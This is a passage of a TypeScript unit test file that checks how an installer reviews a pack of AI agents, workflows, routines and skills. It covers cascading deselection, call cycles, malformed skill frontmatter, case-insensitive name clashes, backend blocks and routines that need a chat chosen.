    expect(c.routines.r1.install).toBe(false)
  })

  it('is safe on a cycle', () => {
    const p = withParents()
    ;(p.workflows.get('wf1')!.steps as unknown[]).push({
      ...base,
      id: 'k',
      handle: 'k',
      name: 'Back',
      kind: 'workflow',
      workflow: 'wf3',
      input: ''
    })
    const cyc = reviewOf(p, local(), 't')
    const c = withWorkflowInstall(cyc, cyc.defaults, 'wf2', false)
    expect(Object.values(c.workflows).map((w) => w.install)).toEqual([false, false, false])
  })

  it('a ticked workflow that calls an unticked one is a blocker naming both', () => {
    const wfs: PackChoices['workflows'] = { ...r.defaults.workflows }
    wfs.wf1 = { ...wfs.wf1, install: false }
    wfs.wf3 = { ...wfs.wf3, install: false }
    const c: PackChoices = { ...r.defaults, folders: { f1: '/a', f2: '/b' }, workflows: wfs }
    expect(installBlockers(r, c)).toEqual([PACK_TEXT.needsWorkflow('Parent', 'Review PR')])
  })
})

describe('withAgentInstall', () => {
  it('cascades to workflows and routines naming the agent', () => {
    const r = review()
    const c = withAgentInstall(r, r.defaults, 'tester', false)
    expect(c.agents.tester.install).toBe(false)
    expect(c.workflows.wf1.install).toBe(false)
    expect(c.routines.r1.install).toBe(false)
    expect(c.agents.coder.install).toBe(true)
    expect(r.defaults.workflows.wf1.install).toBe(true)
  })

  it('unticking an agent no automation names leaves them ticked, ticking never re-ticks them', () => {
    const r = review()
    const off = withAgentInstall(r, r.defaults, 'zumi-bot', false)
    expect(off.workflows.wf1.install).toBe(true)
    const down = withAgentInstall(r, r.defaults, 'tester', false)
    const up = withAgentInstall(r, down, 'tester', true)
    expect(up.agents.tester.install).toBe(true)
    expect(up.workflows.wf1.install).toBe(false)
  })
})

describe('blocked items, case-insensitive clashes and the chat a routine needs', () => {
  const skillPack = (md: string): Pack => {
    const p = pack()
    p.skills.set('pr-review', new Map([...p.skills.get('pr-review')!, ['SKILL.md', enc.encode(md)]]))
    return p
  }
  const skillOf = (md: string) => reviewOf(skillPack(md), local({ skillNames: [] }), 't').skills[0]!

  it('a skill whose SKILL.md names another skill, or has broken frontmatter, is blocked and unticked', () => {
    for (const md of ['---\nname: other\ndescription: d\n---\nB\n', '---\nname: [oops\n---\nB\n']) {
      const s = skillOf(md)
      expect(s.blocked, md).toBe(PACK_TEXT.badSkill)
    }
    const r = reviewOf(skillPack('---\nname: other\n---\n'), local(), 't')
    expect(r.defaults.skills['pr-review'].install).toBe(false)
    const c = structuredClone(r.defaults)
    c.skills['pr-review'].install = true
    expect(installBlockers(r, c)).toContain(PACK_TEXT.badSkill)
  })

  it('a skill that names itself, or names nothing, is installable', () => {
    for (const md of ['---\nname: pr-review\n---\nB\n', '---\ndescription: d\n---\nB\n', 'No frontmatter\n'])
      expect(skillOf(md).blocked, md).toBeNull()
  })

  it('an agent or skill name clashes with a local one that differs only in letter case', () => {
    const r = reviewOf(pack(), local({ agentNames: ['Coder'], skillNames: ['PR-Review'] }), 't')
    expect(r.agents.find((a) => a.packName === 'coder')).toMatchObject({ clash: true, suggestedName: 'coder-2' })
    expect(r.skills[0]!.clash).toBe(true)
    const c = structuredClone(r.defaults)
    c.agents.coder.name = 'coder'
    expect(installBlockers(r, withFolders(c))).toContain(PACK_TEXT.nameTaken('coder'))
  })

  it('backend blocks on agents, workflows and routines mark them and untick them and what needs them', () => {
    const r = reviewOf(pack(), local({ agentNames: [] }), 't', {
      agents: { tester: 'tester refused' },
      workflows: { wf1: PACK_TEXT.badFile }
    })
    expect(r.agents.find((a) => a.packName === 'tester')!.blocked).toBe('tester refused')
    expect(r.workflows[0]!.blocked).toBe(PACK_TEXT.badFile)
    expect(r.defaults.agents.tester.install).toBe(false)
    expect(r.defaults.agents.coder.install).toBe(true)
    expect(r.defaults.workflows.wf1.install).toBe(false)
    // The routine runs the unticked agent, so it follows.
    expect(r.defaults.routines.r1.install).toBe(false)
  })

  it('an agent the pack file cannot be read keeps badAgent over a backend block', () => {
    const p = pack()
    p.agents.set('tester', 'no frontmatter')
    const r = reviewOf(p, local(), 't', { agents: { tester: 'other' } })
    expect(r.agents.find((a) => a.packName === 'tester')!.blocked).toBe(PACK_TEXT.badAgent)
  })

  it('a routine whose target is a chat needs one picked', () => {
    const p = pack()
    p.routines.set('r1', routine({ target: { kind: 'chat', chatId: placeholder('chat', 'c1') } } as never))
    const r = reviewOf(p, local({ agentNames: [] }), 't')
    expect(r.routines[0]!.needsChat).toBe('c1')
    expect(r.workflows[0]!.needsChat).toBeNull()
    const c = withFolders(r.defaults)
    expect(installBlockers(r, c)).toContain(PACK_TEXT.pickChat('Daily'))
    c.chats = { c1: 'chat-id' }
    expect(installBlockers(r, c)).not.toContain(PACK_TEXT.pickChat('Daily'))
  })
})
